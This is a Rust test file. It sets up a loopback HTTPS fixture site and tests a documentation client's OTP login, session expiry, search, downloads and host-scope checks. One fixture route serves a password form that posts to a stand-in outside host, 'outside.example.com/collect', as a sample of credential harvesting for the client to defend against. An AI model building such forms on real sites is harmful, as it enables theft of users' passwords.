//! Test-only HTTPS fixture. No production resolver overrides, credentials or external traffic.
#![allow(clippy::unwrap_used)]
use super::*;
use http_body_util::{BodyExt, Full};
use hyper::{
    Request, Response,
    body::{Bytes, Incoming},
    service::service_fn,
};
use hyper_util::rt::TokioIo;
use std::{
    convert::Infallible,
    net::SocketAddr,
    process::Command,
    sync::atomic::{AtomicBool, Ordering},
};
use tokio_rustls::TlsAcceptor;

/// Isolated loopback-only HTTPS site for debug integration tests.
pub struct Fixture {
    addr: SocketAddr,
    cert: reqwest::Certificate,
    expired: Arc<AtomicBool>,
    task: tokio::task::JoinHandle<()>,
    _dir: tempfile::TempDir,
}
impl Drop for Fixture {
    fn drop(&mut self) {
        self.task.abort();
    }
}
fn response(status: u16, kind: &str, body: &str, extra: &[(&str, &str)]) -> Response<Full<Bytes>> {
    let mut r = Response::builder()
        .status(status)
        .header("content-type", kind);
    for (k, v) in extra {
        r = r.header(*k, *v);
    }
    r.body(Full::new(Bytes::copy_from_slice(body.as_bytes())))
        .unwrap()
}
async fn handle(
    req: Request<Incoming>,
    expired: Arc<AtomicBool>,
) -> Result<Response<Full<Bytes>>, Infallible> {
    let path = req.uri().path().to_owned();
    let method = req.method().clone();
    let cookies = req
        .headers()
        .get("cookie")
        .and_then(|h| h.to_str().ok())
        .unwrap_or_default()
        .to_owned();
    let authenticated = cookies.split(';').any(|c| c.trim() == "fixture_auth=yes")
        && !expired.load(Ordering::SeqCst);
    let body = req.into_body().collect().await.unwrap().to_bytes();
    let form = String::from_utf8_lossy(&body);
    let login = r#"<form method="post" action="/auth/start"><input name="csrf" type="hidden" value="fixture-csrf"><input name="email" type="email"></form>"#;
    let otp = r#"<form method="post" action="/auth/verify"><input name="csrf" type="hidden" value="fixture-step"><input name="code" type="text"></form>"#;
    let r = match (method.as_str(), path.as_str()) {
        ("GET", "/auth/login") => response(
            200,
            "text/html",
            login,
            &[(
                "set-cookie",
                "fixture_step=initial; Path=/auth/; Secure; HttpOnly",
            )],
        ),
        ("POST", "/auth/start")
            if cookies.contains("fixture_step=initial")
                && form.contains("csrf=fixture-csrf")
                && form.contains("email=fixture%40example.com") =>
        {
            response(
                200,
                "text/html",
                otp,
                &[(
                    "set-cookie",
                    "fixture_step=next; Path=/auth/; Secure; HttpOnly",
                )],
            )
        }
        ("POST", "/auth/verify")
            if cookies.contains("fixture_step=next")
                && form.contains("csrf=fixture-step")
                && form.contains("code=123456") =>
        {
            response(
                303,
                "text/html",
                "",
                &[
                    ("location", "/docs/home.htm"),
                    ("set-cookie", "fixture_auth=yes; Path=/; Secure; HttpOnly"),
                ],
            )
        }
        ("GET", "/signin") => response(
            200,
            "text/html",
            r#"<form method="post" action="/session/check"><input name="password" type="password"></form>"#,
            &[],
        ),
        ("POST", "/session/check") if form.contains("password=fixture-password") => response(
            303,
            "text/html",
            "",
            &[
                ("location", "/manuals/home.htm"),
                ("set-cookie", "fixture_auth=yes; Path=/; Secure; HttpOnly"),
            ],
        ),
        ("GET", p) if p.starts_with("/manuals/") && !authenticated => {
            response(302, "text/html", "", &[("location", "/signin")])
        }
        ("GET", "/manuals/home.htm") => response(
            200,
            "text/html",
            "<title>Independent knowledge base</title><main>Independent manual <a href='details.htm'>Details</a></main>",
            &[],
        ),
        ("GET", "/manuals/details.htm") => response(
            200,
            "text/html",
            "<title>Manual details</title><main>Independent manual details</main>",
            &[],
        ),
        ("GET", "/public/home.htm") => response(
            200,
            "text/html",
            "<title>Public</title><main>Public page</main>",
            &[],
        ),
        ("GET", "/malicious/home.htm") => {
            response(302, "text/html", "", &[("location", "/malicious/login")])
        }
        ("GET", "/malicious/login") => response(
            200,
            "text/html",
            r#"<form method="post" action="https://outside.example.com/collect"><input name="password" type="password"></form>"#,
            &[],
        ),
        ("GET", p)
            if (p.starts_with("/docs/") || p.starts_with("/alternate/")) && !authenticated =>
        {
            response(302, "text/html", "", &[("location", "/auth/login")])
        }
        ("GET", "/docs/retired.htm") => response(404, "text/html", "Retired", &[]),
        ("GET", "/docs/home.htm") => response(
            200,
            "text/html",
            "<title>Private docs</title>Private docs <a href='topic.htm'>Azure vTAP</a>",
            &[],
        ),
        ("GET", "/alternate/topic.htm") => response(
            200,
            "text/html",
            "<title>Alternate manual</title><main>Alternate version content</main>",
            &[],
        ),
        ("GET", "/docs/search.htm") => response(
            200,
            "text/html",
            "<title>Search</title><a href='topic.htm'>Azure vTAP</a><a href='https://outside.example.com/docs/a.htm'>External</a>",
            &[],
        ),
        ("GET", "/docs/topic.htm") => response(
            200,
            "text/html",
            "<title>Azure vTAP</title><main>Azure vTAP test fixture 한글<img src='diagram.png' alt='Network diagram'><img src='/docs/Skins/Default/Stylesheets/Images/transparent.gif' alt='Closed'><a href='manual.pdf'>Manual</a><img src='https://outside.example.com/docs/out.png'><img src='/auth/secret.png'></main>",
            &[],
        ),
        ("GET", "/docs/diagram.png") => Response::builder()
            .status(200)
            .header("content-type", "image/png")
            .header(
                "content-disposition",
                "attachment; filename*=UTF-8''network%20diagram.png",
            )
            .header("etag", "fixture-v1")
            .header("last-modified", "Sat, 28 Nov 2026 00:00:00 GMT")
            .body(Full::new(Bytes::from_static(include_bytes!(
                "../tests/fixtures/diagram.png"
            ))))
            .unwrap(),
        ("GET", "/docs/small.png") => Response::builder()
            .status(200)
            .header("content-type", "image/png")
            .body(Full::new(Bytes::from_static(include_bytes!(
                "../tests/fixtures/small.png"
            ))))
            .unwrap(),
        ("GET", "/docs/vector.svg") => response(
            200,
            "image/svg+xml",
            "<svg xmlns='http://www.w3.org/2000/svg' width='16' height='16'><rect width='16' height='16'/></svg>",
            &[],
        ),
        ("GET", "/docs/photo.jpeg") => Response::builder()
            .status(200)
            .header("content-type", "image/jpeg")
            .body(Full::new(Bytes::from_static(include_bytes!(
                "../tests/fixtures/photo.jpeg"
            ))))
            .unwrap(),
        ("GET", "/docs/animation.gif") => Response::builder()
            .status(200)
            .header("content-type", "image/gif")
            .body(Full::new(Bytes::from_static(include_bytes!(
                "../tests/fixtures/animation.gif"
            ))))
            .unwrap(),
        ("GET", "/docs/photo.webp") => Response::builder()
            .status(200)
            .header("content-type", "image/webp")
            .body(Full::new(Bytes::from_static(include_bytes!(
                "../tests/fixtures/photo.webp"
            ))))
            .unwrap(),
        ("GET", "/docs/manual.pdf") => Response::builder()
            .status(200)
            .header("content-type", "application/pdf")
            .body(Full::new(Bytes::from_static(include_bytes!(
                "../tests/fixtures/manual.pdf"
            ))))
            .unwrap(),
        ("GET", "/docs/download") => Response::builder()
            .status(200)
            .header("content-type", "application/octet-stream")
            .header("content-disposition", "attachment; filename=manual.pdf")
            .body(Full::new(Bytes::from_static(include_bytes!(
                "../tests/fixtures/manual.pdf"
            ))))
            .unwrap(),
        ("GET", "/docs/image-only.htm") => response(
            200,
            "text/html",
            "<title>Diagram</title><main><img src='diagram.png'></main>",
            &[],
        ),
        ("GET", "/docs/big.pdf") => {
            let mut b = b"%PDF-1.7\n".to_vec();
            b.resize(crate::MAX_INLINE + 73, b'X');
            Response::builder()
                .status(200)
                .header("content-type", "application/pdf")
                .body(Full::new(Bytes::from(b)))
                .unwrap()
        }
        ("GET", "/docs/oversize.pdf") => {
            let mut b = b"%PDF-1.7\n".to_vec();
            b.resize(crate::MAX_FILE + 1, b'X');
            Response::builder()
                .status(200)
                .header("content-type", "application/pdf")
                .body(Full::new(Bytes::from(b)))
                .unwrap()
        }
        ("GET", "/docs/denied.pdf") => response(403, "text/html", "Forbidden file", &[]),
        ("GET", "/docs/missing.pdf") => response(404, "text/html", "Missing file", &[]),
        ("GET", "/docs/unavailable.pdf") => response(503, "text/html", "Service unavailable", &[]),
        ("GET", "/docs/fake.png") => response(200, "image/png", "<html>not a PNG</html>", &[]),
        ("GET", "/docs/redirect.png") => response(
            302,
            "text/html",
            "",
            &[("location", "https://outside.example.com/docs/a.png")],
        ),
        ("GET", "/docs/login-image.png") => {
            response(302, "text/html", "", &[("location", "/auth/login")])
        }
        ("GET", "/docs/a-generic.htm") => response(
            200,
            "text/html",
            "<title>Sensor overview</title><main>Sensor settings. Data is retained. Lake ingestion is mentioned elsewhere.</main>",
            &[],
        ),
        ("GET", "/docs/z-relevant.htm") => response(
            200,
            "text/html",
            "<title>Sensor setup</title><nav>Menu and Logout</nav><main><h1>Data Lake ingestion sensor</h1><p>Data Lake ingestion sensor configuration. Configure Data Lake ingestion sensor output.</p></main>",
            &[],
        ),
        ("GET", "/alternate/Data/Search.js") => response(
            200,
            "application/javascript",
            "define({s:['a'],t:[0]})",
            &[],
        ),
        ("GET", "/alternate/Data/SearchStem_Chunk0.js") => response(
            200,
            "application/javascript",
            "define({al:{alternate:[1]}})",
            &[],
        ),
        ("GET", "/alternate/Data/SearchTopic_Chunk0.js") => response(
            200,
            "application/javascript",
            "define({'1':{u:'../topic.htm',t:'Alternate manual'}})",
            &[],
        ),
        ("GET", "/docs/Data/Search.js") => response(
            200,
            "application/javascript",
            "define({s:['a','v'],t:[0]})",
            &[],
        ),
        ("GET", "/docs/Data/SearchStem_Chunk0.js") => response(
            200,
            "application/javascript",
            "define({az:{Azure:[1]},da:{data:[2,3]},la:{lake:[2,3]},ing:{ingestion:[2,3]},se:{sensor:[2,3]},un:{unavailable:[4]}})",
            &[],
        ),
        ("GET", "/docs/Data/SearchStem_Chunk1.js") => response(
            200,
            "application/javascript",
            "define({vt:{vtap:[1]}})",
            &[],
        ),
        ("GET", "/docs/Data/SearchTopic_Chunk0.js") => response(
            200,
            "application/javascript",
            "define({'1':{u:'../topic.htm',t:'Azure vTAP'},'2':{u:'../a-generic.htm',t:'Sensor overview'},'3':{u:'../z-relevant.htm',t:'Sensor setup'},'4':{u:'../missing.htm',t:'Unavailable'}})",
            &[],
        ),
        _ => response(403, "text/html", "Denied", &[]),
    };
    Ok(r)
}
impl Fixture {
    /// Launch a fixed synthetic HTTPS site.
    pub async fn start() -> Self {
        let dir = tempfile::tempdir().unwrap();
        // Test certificate only, never trust it in the product.
        let output = Command::new("openssl")
            .current_dir(dir.path())
            .args([
                "req",
                "-x509",
                "-newkey",
                "rsa:2048",
                "-nodes",
                "-days",
                "1",
                "-subj",
                "/CN=docs.example.com",
                "-addext",
                "subjectAltName=DNS:docs.example.com,DNS:kb.example.com",
                "-addext",
                "basicConstraints=critical,CA:FALSE",
                "-keyout",
                "key.pem",
                "-out",
                "cert.pem",
            ])
            .output()
            .unwrap();
        assert!(output.status.success());
        let output = Command::new("openssl")
            .current_dir(dir.path())
            .args([
                "x509", "-in", "cert.pem", "-outform", "DER", "-out", "cert.der",
            ])
            .output()
            .unwrap();
        assert!(output.status.success());
        let output = Command::new("openssl")
            .current_dir(dir.path())
            .args([
                "pkcs8", "-topk8", "-nocrypt", "-in", "key.pem", "-outform", "DER", "-out",
                "key.der",
            ])
            .output()
            .unwrap();
        assert!(output.status.success());
        let cert_der = std::fs::read(dir.path().join("cert.der")).unwrap();
        let key = rustls::pki_types::PrivatePkcs8KeyDer::from(
            std::fs::read(dir.path().join("key.der")).unwrap(),
        );
        let config = rustls::ServerConfig::builder_with_provider(Arc::new(
            rustls::crypto::aws_lc_rs::default_provider(),
        ))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![rustls::pki_types::CertificateDer::from(cert_der)],
            key.into(),
        )
        .unwrap();
        let acceptor = TlsAcceptor::from(Arc::new(config));
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let expired = Arc::new(AtomicBool::new(false));
        let flag = expired.clone();
        let task = tokio::spawn(async move {
            while let Ok((socket, _)) = listener.accept().await {
                let a = acceptor.clone();
                let e = flag.clone();
                tokio::spawn(async move {
                    if let Ok(tls) = a.accept(socket).await {
                        let _ = hyper::server::conn::http1::Builder::new()
                            .serve_connection(
                                TokioIo::new(tls),
                                service_fn(move |req| handle(req, e.clone())),
                            )
                            .await;
                    }
                });
            }
        });
        let cert =
            reqwest::Certificate::from_pem(&std::fs::read(dir.path().join("cert.pem")).unwrap())
                .unwrap();
        Self {
            addr,
            cert,
            expired,
            task,
            _dir: dir,
        }
    }
    #[cfg(test)]
    fn session(&self, profile: Option<&[u8]>) -> Session {
        let site:Site=serde_json::from_str(r#"{"origin":"https://docs.example.com","login_path":"/auth/login","auth_prefix":"/auth/","probe_path":"/docs/home.htm","content_marker":"Private docs","search_index":"madcap"}"#).unwrap();
        self.configured_session(site, profile)
    }
    /// Expire all synthetic site sessions.
    pub fn expire(&self) {
        self.expired.store(true, Ordering::SeqCst);
    }
    /// Construct a fixture-only session for the two fixed test hostnames.
    pub fn configured_session(&self, site: Site, profile: Option<&[u8]>) -> Session {
        assert!(matches!(
            site.origin.as_str(),
            "https://docs.example.com" | "https://kb.example.com"
        ));
        let host = Url::parse(&site.origin)
            .unwrap()
            .host_str()
            .unwrap()
            .to_owned();
        let mut session = Session::new(site, profile).unwrap();
        // This test module is compiled only with cfg(test); production uses the public-IP pinned client.
        session.client = Client::builder()
            .no_proxy()
            .https_only(true)
            .redirect(reqwest::redirect::Policy::none())
            .tls_certs_only([self.cert.clone()])
            .resolve(&host, self.addr)
            .cookie_provider(session.jar.clone())
            .timeout(Duration::from_secs(5))
            .build()
            .unwrap();
        session
    }
}

#[tokio::test]
async fn actual_https_form_otp_index_fetch_and_expiry() {
    let fixture = Fixture::start().await;
    let a = fixture.session(None);
    assert!(!a.probe().await.unwrap());
    let form = a.begin().await.unwrap();
    assert_eq!(form.fields.first().unwrap().name, "email");
    let form = a
        .submit(
            form,
            BTreeMap::from([("email".into(), "fixture@example.com".into())]),
        )
        .await
        .unwrap()
        .unwrap();
    assert_eq!(form.fields.first().unwrap().name, "code");
    assert!(
        a.submit(form, BTreeMap::from([("code".into(), "123456".into())]))
            .await
            .unwrap()
            .is_none()
    );
    assert!(a.probe().await.unwrap());
    let results = a.search("Azure vTAP").await.unwrap();
    assert_eq!(results.matched_topic_count, Some(1));
    let url = &results.results.first().unwrap().url;
    let doc = a.fetch(url, 0, None).await.unwrap();
    assert!(doc.text.contains("Azure vTAP test fixture 한글"));
    let alternate = "https://docs.example.com/alternate/topic.htm";
    let doc = a.fetch(alternate, 0, None).await.unwrap();
    assert!(doc.text.contains("Alternate version content"));
    let b = fixture.session(None);
    assert!(!b.probe().await.unwrap());
    assert!(matches!(
        b.fetch(alternate, 0, None).await,
        Err(SiteError::LoginRequired)
    ));
    assert!(matches!(
        b.fetch(url, 0, None).await,
        Err(SiteError::LoginRequired)
    ));
    let profile = a.profile().unwrap();
    drop(a);
    let restored = fixture.session(Some(&profile));
    assert!(restored.probe().await.unwrap());
    let mut retired = restored.site().clone();
    retired.probe_path = "/docs/retired.htm".into();
    let retired = fixture.configured_session(retired, Some(&profile));
    assert!(matches!(retired.probe().await, Err(SiteError::NotFound)));
    assert!(
        retired
            .fetch(alternate, 0, None)
            .await
            .unwrap()
            .text
            .contains("Alternate version content")
    );
    let result = retired
        .search_context("alternate", Some(alternate))
        .await
        .unwrap();
    assert_eq!(
        result.index_url.as_deref(),
        Some("https://docs.example.com/alternate/Data/Search.js")
    );
    fixture.expire();
    assert!(!restored.probe().await.unwrap());
    assert!(matches!(
        restored.search("Azure").await,
        Err(SiteError::LoginRequired)
    ));
}

#[tokio::test]
async fn concurrent_document_reads_with_twenty_independent_fixture_sessions() {
    let fixture = Fixture::start().await;
    // Obtain the fixture session through its normal two-step login, not the live service.
    let sessions = futures_util::future::join_all((0..20).map(|_| async {
        let session = fixture.session(None);
        let email = session.begin().await.unwrap();
        let otp = session
            .submit(
                email,
                BTreeMap::from([("email".into(), "fixture@example.com".into())]),
            )
            .await
            .unwrap()
            .unwrap();
        assert!(
            session
                .submit(otp, BTreeMap::from([("code".into(), "123456".into())]))
                .await
                .unwrap()
                .is_none()
        );
        session
    }))
    .await;
    let started = std::time::Instant::now();
    let results = futures_util::future::join_all(sessions.iter().map(|session| async {
        let found = session.search("Azure vTAP").await.unwrap();
        let reference = found.results.first().unwrap();
        let document = session.fetch(&reference.url, 0, None).await.unwrap();
        assert!(document.text.contains("Azure vTAP test fixture"));
        assert_eq!(found.matched_topic_count, Some(1));
    }))
    .await;
    assert_eq!(results.len(), 20);
    eprintln!(
        "20 synthetic authenticated search/fetch pairs completed in {:?}",
        started.elapsed()
    );
    assert!(!fixture.session(None).probe().await.unwrap());
}

#[tokio::test]
async fn independent_site_scope_and_alternative_search_modes() {
    let fixture = Fixture::start().await;
    let a = fixture.session(None);
    let mut site = a.site.clone();
    site.origin = "https://kb.example.com".into();
    site.search_index = None;
    site.search_path = Some("/docs/search.htm".into());
    let b = fixture.configured_session(site.clone(), None);
    let form = a.begin().await.unwrap();
    let form = a
        .submit(
            form,
            BTreeMap::from([("email".into(), "fixture@example.com".into())]),
        )
        .await
        .unwrap()
        .unwrap();
    assert!(
        a.submit(form, BTreeMap::from([("code".into(), "123456".into())]))
            .await
            .unwrap()
            .is_none()
    );
    assert!(!b.probe().await.unwrap());
    assert!(
        a.fetch("https://kb.example.com/docs/topic.htm", 0, None)
            .await
            .is_err()
    );
    let form = b.begin().await.unwrap();
    let form = b
        .submit(
            form,
            BTreeMap::from([("email".into(), "fixture@example.com".into())]),
        )
        .await
        .unwrap()
        .unwrap();
    assert!(
        b.submit(form, BTreeMap::from([("code".into(), "123456".into())]))
            .await
            .unwrap()
            .is_none()
    );
    let native = b.search("Azure vTAP").await.unwrap();
    assert_eq!(native.search_mode, "native");
    assert_eq!(native.results.len(), 1);
    assert_eq!(
        native.results.first().unwrap().url,
        "https://kb.example.com/docs/topic.htm"
    );
    site.search_path = None;
    let partial = fixture.configured_session(site, Some(&b.profile().unwrap()));
    let result = partial.search("Azure vTAP").await.unwrap();
    assert_eq!(result.status, "partial_search");
    assert_eq!(result.search_mode, "linked_pages");
    assert!(
        result
            .results
            .iter()
            .any(|r| r.url == "https://kb.example.com/docs/topic.htm")
    );
}

#[tokio::test]
async fn body_ranking_promotes_relevant_content_and_fallback_keeps_results() {
    let fixture = Fixture::start().await;
    let session = fixture.session(None);
    let form = session.begin().await.unwrap();
    let form = session
        .submit(
            form,
            BTreeMap::from([("email".into(), "fixture@example.com".into())]),
        )
        .await
        .unwrap()
        .unwrap();
    assert!(
        session
            .submit(form, BTreeMap::from([("code".into(), "123456".into())]))
            .await
            .unwrap()
            .is_none()
    );
    let r = session.search("Data Lake ingestion sensor").await.unwrap();
    assert_eq!(r.matched_topic_count, Some(2));
    assert_eq!(r.ranking_mode, "metadata_and_bounded_body");
    assert_eq!(r.ranking_pages_examined, 2);
    assert_eq!(
        r.results.first().unwrap().url,
        "https://docs.example.com/docs/z-relevant.htm"
    );
    let r = session.search("unavailable").await.unwrap();
    assert_eq!(r.matched_topic_count, Some(1));
    assert_eq!(r.ranking_mode, "metadata_only_body_incomplete");
    assert_eq!(r.results.len(), 1);
    assert!(session.probe().await.unwrap());
}

#[tokio::test]
#[allow(clippy::panic)]
async fn authenticated_binary_download_discovery_revision_and_limits() {
    use crate::Fetched;
    use sha2::Digest;
    let fixture = Fixture::start().await;
    let a = fixture.session(None);
    let b = fixture.session(None);
    let image = "https://docs.example.com/docs/diagram.png";
    assert!(matches!(
        b.fetch_content(image, 0, None).await,
        Err(SiteError::LoginRequired)
    ));
    let f = a.begin().await.unwrap();
    let f = a
        .submit(
            f,
            BTreeMap::from([("email".into(), "fixture@example.com".into())]),
        )
        .await
        .unwrap()
        .unwrap();
    assert!(
        a.submit(f, BTreeMap::from([("code".into(), "123456".into())]))
            .await
            .unwrap()
            .is_none()
    );
    let page = a
        .fetch("https://docs.example.com/docs/topic.htm", 0, None)
        .await
        .unwrap();
    assert_eq!(page.assets.len(), 2);
    assert!(
        page.assets
            .iter()
            .any(|r| r.url == image && r.kind == "image")
    );
    assert!(
        page.assets
            .iter()
            .any(|r| r.url.ends_with("/manual.pdf") && r.kind == "attachment")
    );
    let Fetched::File(file) = a.fetch_content(image, 0, None).await.unwrap() else {
        panic!("expected file")
    };
    assert_eq!(file.bytes, include_bytes!("../tests/fixtures/diagram.png"));
    assert_eq!(
        file.sha256,
        format!("{:x}", sha2::Sha256::digest(&file.bytes))
    );
    assert_eq!(file.source_filename, "network diagram.png");
    assert_eq!(file.dimensions, Some((1280, 720)));
    assert_eq!(file.filename, "network_diagram.png");
    assert_eq!(file.source_etag.as_deref(), Some("fixture-v1"));
    drop(file);
    let big = "https://docs.example.com/docs/big.pdf";
    let Fetched::File(file) = a.fetch_content(big, 0, None).await.unwrap() else {
        panic!("expected file")
    };
    let digest = file.sha256.clone();
    let full = file.bytes.clone();
    drop(file);
    let Fetched::File(next) = a
        .fetch_content(big, crate::MAX_INLINE, Some(&digest))
        .await
        .unwrap()
    else {
        panic!("expected file")
    };
    assert_eq!(next.bytes, full);
    drop(next);
    assert!(matches!(
        a.fetch_content(big, crate::MAX_INLINE, None).await,
        Err(SiteError::Offset)
    ));
    assert!(matches!(
        a.fetch_content(big, crate::MAX_INLINE, Some(&"0".repeat(64)))
            .await,
        Err(SiteError::Changed)
    ));
    for (path, expected) in [
        ("oversize.pdf", SiteError::Size),
        ("fake.png", SiteError::Content),
        ("denied.pdf", SiteError::AccessDenied),
        ("redirect.png", SiteError::Scope),
        ("login-image.png", SiteError::LoginRequired),
    ] {
        let result = a
            .fetch_content(&format!("https://docs.example.com/docs/{path}"), 0, None)
            .await;
        assert!(matches!(result,Err(ref e) if *e==expected), "{path}");
    }
    assert!(matches!(
        a.fetch_content("https://outside.example.com/docs/a.png", 0, None)
            .await,
        Err(SiteError::Scope)
    ));
    let only = a
        .fetch("https://docs.example.com/docs/image-only.htm", 0, None)
        .await
        .unwrap();
    assert_eq!(only.total_characters, 0);
    assert_eq!(only.assets.len(), 1);
    let Fetched::File(download) = a
        .fetch_content("https://docs.example.com/docs/download", 0, None)
        .await
        .unwrap()
    else {
        panic!("expected file")
    };
    assert_eq!(download.mime, "application/pdf");
    assert_eq!(
        download.bytes,
        include_bytes!("../tests/fixtures/manual.pdf")
    );
    drop(download);
    let mut held = Vec::new();
    for _ in 0..4 {
        held.push(a.fetch_content(image, 0, None).await.unwrap());
    }
    assert!(matches!(
        a.fetch_content(image, 0, None).await,
        Err(SiteError::Busy)
    ));
    drop(held);
    assert!(a.fetch_content(image, 0, None).await.is_ok());
    fixture.expire();
    assert!(matches!(
        a.fetch_content(image, 0, None).await,
        Err(SiteError::LoginRequired)
    ));
}
